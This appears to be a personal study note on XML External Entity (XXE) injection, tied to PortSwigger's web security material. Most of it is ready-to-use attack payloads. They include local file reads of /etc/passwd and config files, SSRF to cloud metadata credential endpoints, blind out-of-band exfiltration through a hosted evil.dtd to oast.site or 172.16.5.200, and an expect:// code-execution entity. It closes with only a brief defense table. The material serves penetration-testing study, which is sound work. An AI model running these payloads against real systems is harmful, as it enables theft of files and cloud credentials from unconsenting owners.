# 📄 XML External Entity (XXE) Injection
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app parses XML you control and the parser resolves external entities (DTDs).
>
> **FLOW:** FIND XML INPUT → DEFINE ENTITY → READ FILE / SSRF → BLIND? GO OOB VIA EXTERNAL DTD
>
> **PRIMARY CHECKS:** inject `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///etc/passwd">>`
>
> **GOAL:** Read local files, perform SSRF, exfiltrate data out-of-band, sometimes DoS/RCE.

---

## 🎯 OBJECTIVE

Any endpoint accepting XML (SOAP, SAML, `Content-Type: application/xml`, SVG/DOCX/XLSX uploads) may resolve **external entities**. You declare an entity that points at a file or URL, reference it in the document, and the parser fetches it for you — turning an XML field into a file-read or SSRF primitive. When nothing is reflected, you escalate to **blind OOB** exfiltration using an external DTD.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Look for any XML body. Even if the UI sends JSON, try switching `Content-Type: application/xml` and sending XML — some parsers accept both. Inject a doctype and reference an entity where a value is echoed.

---

# 💥 02 — EXPLOITATION

## In-band file read
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

## SSRF via XXE
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

## Blind — Out-of-Band (external DTD)
> [!WHEN]
> The entity isn't reflected anywhere. Host a malicious DTD and exfiltrate.
```xml
<!-- Injected into the target -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://oast.site/evil.dtd"> %xxe; ]>
```
```xml
<!-- evil.dtd hosted on your server -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://oast.site/?x=%file;'>">
%eval;
%exfil;
```

## Error-based blind (data in the error message)
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval; %err;
```

## Via file upload (SVG)
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text x="0" y="20">&xxe;</text></svg>
```

> [!WARNING]
> `php://filter` lets you base64-read files that would otherwise break XML parsing:
> ```xml
> <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
> ```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> The response echoes `/etc/passwd` contents, cloud metadata returns, or your OAST server receives a request whose path/subdomain contains the exfiltrated file contents.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| **Disable DTDs / external entities** | The definitive fix — `disallow-doctype-decl`, `FEATURE_SECURE_PROCESSING` |
| Patch/modern parser | Many are safe by default now; don't re-enable entities |
| Avoid XML where possible | JSON parsers aren't entity-vulnerable |

---

# ⚡ 05 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| File read | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` → `&xxe;` |
| SSRF | `<!ENTITY xxe SYSTEM "http://169.254.169.254/...">` |
| Blind OOB | param entity → external `evil.dtd` → exfil to OAST |
| Base64 read | `php://filter/convert.base64-encode/resource=...` |
| Upload | malicious entity inside an `.svg` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **No reflection ≠ not vulnerable.** If `&xxe;` isn't echoed, switch to an **external DTD** and exfiltrate out-of-band, or use error-based leakage. Try flipping JSON endpoints to `application/xml`. XXE is also a clean path to **SSRF** (hit cloud metadata at `169.254.169.254`) and to reading source/config via `php://filter`.

---

# 🧰 OPERATOR ARSENAL

### Ready external-DTD exfil (host evil.dtd on your box)
```xml
<!-- target payload -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://172.16.5.200/evil.dtd"> %p;]>
<r>&exfil;</r>
```
```xml
<!-- evil.dtd -->
<!ENTITY % f SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://172.16.5.200/?d=%f;'>">
%e; %exfil;
```
### Quick wins
```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd">                 <!-- in-band read -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">  <!-- SSRF→cloud creds -->
<!ENTITY xxe SYSTEM "expect://id">                        <!-- RCE if expect:// enabled -->
```
### Serve the DTD
```bash
python3 -m http.server 80        # on 172.16.5.200
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Tried flipping JSON endpoints to `Content-Type: application/xml`
> - [ ] In-band read first; if no reflection → external-DTD OOB or error-based
> - [ ] Used `php://filter` base64 for files that break the parser
> - [ ] Tested SSRF to cloud metadata (`169.254.169.254`)
> - [ ] Tried file-upload XXE via `.svg`/`.docx`

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
